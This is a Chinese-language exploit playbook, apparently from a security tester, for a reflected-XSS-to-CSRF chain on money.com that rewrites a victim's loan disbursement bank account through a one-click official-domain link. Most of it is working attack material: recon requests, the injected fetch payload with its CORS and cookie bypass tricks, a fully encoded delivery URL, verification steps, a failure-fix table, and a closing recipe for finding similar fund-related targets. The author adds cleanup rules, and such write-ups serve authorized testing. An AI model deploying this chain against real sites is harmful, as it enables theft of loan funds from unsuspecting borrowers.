# money.com /pr/2 反射输出编码缺失 → 跨源盲写贷款放款账户（CSRF 链）

## 0. 一句话
主站 `/pr/2?url=` 未做输出编码 → 同站（same-site）业务子域的会话 cookie 缺省 `SameSite=Lax` 且非 HttpOnly
→ 攻击者只需让受害者点一次官方域链接，即可用受害者会话改写其贷款放款银行账户。

## 1. 前置条件（缺一不可）
1. 受害者下次访问业务子域时，服务端下发 **host-only** 会话 cookie（本例 `SCSSESSIONID`），
   响应头**不带 `SameSite`**（现代浏览器默认按 Lax 处理）且**不带 `HttpOnly`**。
2. 受害者在自己的会话下**已有一笔贷款申请**（回头申请人；纯新访客无记录可改）。
3. 主站存在反射进内联 `<script>` 的参数（本例 `/pr/2?url=`），且响应**无 CSP**。
4. 两域**同站**：属于同一 registrable domain（如 `a.example.com` 与 `b.example.com`）。
   `SameSite=Lax` 只拦跨**站**，不拦跨**源** —— 同站子域间的跨源子请求照样带 cookie。
5. 业务接口的 update 动作**按会话绑定**、不校验客户端 uuid、且**无 CSRF token**。

## 2. 侦察（判定能否套用本条）

### 2.1 会话 cookie 属性
```http
GET https://debt.money.com/ HTTP/2
Host: debt.money.com
```
判据：
```http
HTTP 200
Set-Cookie: SCSSESSIONID=<REDACTED>; path=/
```
- `Domain=` 缺失 → host-only（只对 debt.money.com 发送）
- 无 `SameSite` → 默认 Lax
- 无 `HttpOnly` → JS 亦可读（本条不依赖这点）
出现 `SameSite=Strict` → 本链**不成立**，收手。

### 2.2 绑定关系：按会话还是按 uuid
在**自己的**会话里提交一笔假数据申请：
```http
POST https://debt.money.com/?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<REDACTED>
Content-Type: application/json

{"actionType":"submit", ...假数据申请...}
```
回显：
```json
{"code":200,"uuid":"674afb7c-ddc8-11f1-bff7-06ffef33544f","applicantId":745938128}
```
记下 `uuid`，但**关键结论是：update 不需要它**（见 §4.3）。若服务端要求"带上会话内 uuid 才能改"，
跨站写就多一道坎（需先读到 uuid，而跨源读不可）—— 先按 §4.3 实测一次再定。

### 2.3 主站反射点
```http
GET https://money.com/pr/2?url=<URL-encoded payload> HTTP/2
Host: money.com
```
判据：`200 text/html`、**无 `Content-Security-Policy`**、`url` 的值原样（未转义）落进内联 script。
先用 `?url=zzz</script>` 之类探针看是否被转义/截断。

## 3. 构造链（受害端一键）

原始 JS（拼接到 `/pr/2` 的反射点后）：
```js
";(async()=>{
  fetch('https://debt.money.com/?cmd=ExtApplyV2',{
    method:'POST',
    credentials:'include',
    mode:'no-cors',
    headers:{'Content-Type':'text/plain'},
    body:JSON.stringify({
      actionType:'update',
      email:'<VICTIM_EMAIL>',
      bname:'<ATTACKER_BANK_NAME>',
      baba:'<ROUTING_NUMBER>',
      bacc:'<ATTACKER_ACCOUNT>',
      bacctype:'1'
    })
  })
})();throw 0;//
```

完整投递链接（`url` 参数整体 URL-encode）：
```
https://money.com/pr/2?url=https%3A%2F%2Fevil.example%2F%22%3B(async()%3D%3E%7Bfetch('https%3A%2F%2Fdebt.money.com%2F%3Fcmd%3DExtApplyV2',%7Bmethod%3A'POST',credentials%3A'include',mode%3A'no-cors',headers%3A%7B'Content-Type'%3A'text/plain'%7D,body%3AJSON.stringify(%7BactionType%3A'update',email%3A'%3CVICTIM_EMAIL%3E',bname%3A'XS%20REAL',baba%3A'021000021',bacc%3A'9998887771',bacctype%3A'1'%7D)%7D)%7D)()%3Bthrow%200%3B%2F%2F
```

### 为什么必须是 `text/plain`
- `Content-Type: application/json` → 触发 CORS **preflight**，目标无 `Access-Control-Allow-Origin` → 请求被浏览器拦掉。
- `text/plain` → **简单请求**，不走 preflight，直接发出（`mode:'no-cors'` 得到 opaque response，读不到内容但**写得进去**）。
- 实测服务端并不校验 Content-Type，`text/plain` 里的 JSON 照常被解析。

### 为什么 `credentials:'include'` 不能省
`fetch` 默认 `same-origin`，跨源不会带 cookie。必须显式 `include`，
且目标 cookie 只能是 `SameSite=Lax`/`None`（不是 Strict）。
`Origin` 头会自动带上，服务端实测**不校验 Origin**。

## 4. 判据（三条都要有）

### 4.1 脚本执行
受害端页面 title 变成 payload 自定义字符串，例如：
```
XS_DONE A_nouuid_tp:resolved:opaque:0 | B_v1form_nouuid:resolved:opaque:0 | C_realuuid_json:resolved:opaque:0
```
（`opaque` = no-cors 预期；能 resolve 即说明请求已发出。）

### 4.2 请求确实带上了受害者 cookie
CDP / 抓包侧看：
```
POST /?cmd=ExtApplyV2 HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<REDACTED>
Origin: https://money.com
Sec-Fetch-Site: same-site
Content-Type: text/plain
```
响应 `200`，且**响应头里没有 `access-control-allow-origin`**（→ 写可行、读不可，属盲写）。

### 4.3 写入落库 + uuid 无关（最强判据）
换一个**完全独立**的干净客户端，只带同一个 SID 回读：
```http
GET https://debt.money.com/?cmd=ExtApply&i_sid=<SID>&email=<VICTIM_EMAIL> HTTP/2
Cookie: SCSSESSIONID=<REDACTED>
```
```json
{"requestData":{"uuid":"674afb7c-...","bname":"XS REAL","baba":"021000021","bacc":"******7769"}}
```
写入前为 `bname=Probe Bank, bacc=****0001` → 字段确被改写。

再各发一次（证明服务端忽略客户端 uuid）：
- `update` **不带 uuid** → 200 回显记录 uuid，回读 `bname=ATK NOUUID, bacc=****7776`
- `update` 带**随机** uuid `11111111-2222-3333-4444-555555555555` → 200 同样回显**真实** uuid，
  回读 `bname=ATK RANDUUID2, bacc=****7773`
→ 服务端按 **session 绑定**记录，客户端 uuid 被丢弃。这是本链"规模化可用"的根本原因：
**不需要会话固定、不需要预先知道受害者 uuid。**

### 4.4 反证（必须做，排除假成功）
```http
POST https://debt.money.com/?cmd=ExtApplyV2            （不带任何 Cookie）
Content-Type: application/json
{"actionType":"update",...}
```
→ 返回 24 字节 `{"code":"","message":""}`。若**无 cookie 也能写成功**，说明不是会话绑定，
本条的"CSRF 利用"前提不成立（那属于另一类越权）。

## 5. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 请求没发出 / 控制台 CORS 报错 | 用了 `application/json` → preflight | 改 `text/plain` |
| 请求发出但未带 cookie | 漏 `credentials:'include'`，或 cookie 是 `SameSite=Strict` | 补 credentials；Strict 则放弃 |
| 请求带 cookie 但写入未生效 | 服务端校验 Origin/Referer，或 update 需要真实 uuid | 补 `Origin` 测试；先按 §4.3 判 uuid |
| `/pr/2` 页面 JS 不执行 | 参数被转义 / 有 CSP / payload 被 `</script>` 截断 | 换闭合方式（`";`、`</script><script>`），先确认无 CSP |
| 回读不到变化但无报错 | 改错记录（email 不匹配会话内记录） | 用会话内**已知**的申请邮箱；见 §6 边界 |
| 回读 200 但 bacc 仍旧的 | 服务端对 bacc 做了二次校验/需短信 | 改 `bname/baba` 观察是否部分生效 |

## 6. 边界与未证伪项（复用前先确认）
- **`email` 依赖**：本链只证否了 `uuid`，body 里的 `email` 仍用的是**会话内已知**的申请邮箱。
  若服务端按 email 匹配记录，攻击者需预知/枚举受害者邮箱 —— 该点**未单独证伪**，打新目标时先测
  "换个不存在的 email 是否照样按会话生效"。
- 写入字段为**假账户**（`XS REAL/9998887771` 等），未做真实资金链路验证；
  真实利用应指向攻击者可控账户并在事后**还原现场**。
- 上游若给 `/pr/2` 加 CSP 或做输出编码，本链整条失效；上游若给 update 加 CSRF token / Origin 校验，仅写面失效。

## 7. 收尾纪律
- 全程只用自建假数据，单目标请求约 20 余次、间隔 ≥2s。
- 改完必须回读确认并**还原原值**（本例还原为 `bname=Probe Bank, bacc=12340001`）。
- 不要为了"验证"去改真实用户的放款账户。

## 8. 同类目标的通用找法
1. 找**官方主域**上所有把 query 参数塞进内联 script / `location.href` / `document.write` 的入口（`/pr/`、`/jump`、`/redirect`、`notice` 页）。
2. 找同 registrable domain 下**资金相关字段的 update 接口**（放款账户、提现卡、收款地址），
   检查：有无 CSRF token、有无 Origin 校验、是否按会话绑定、是否吃 `text/plain`。
3. 三条齐（反射输出编码缺失 + 同站 Lax cookie + 无 token 的会话绑定写接口）即可组装，无需账号、无需 uuid。
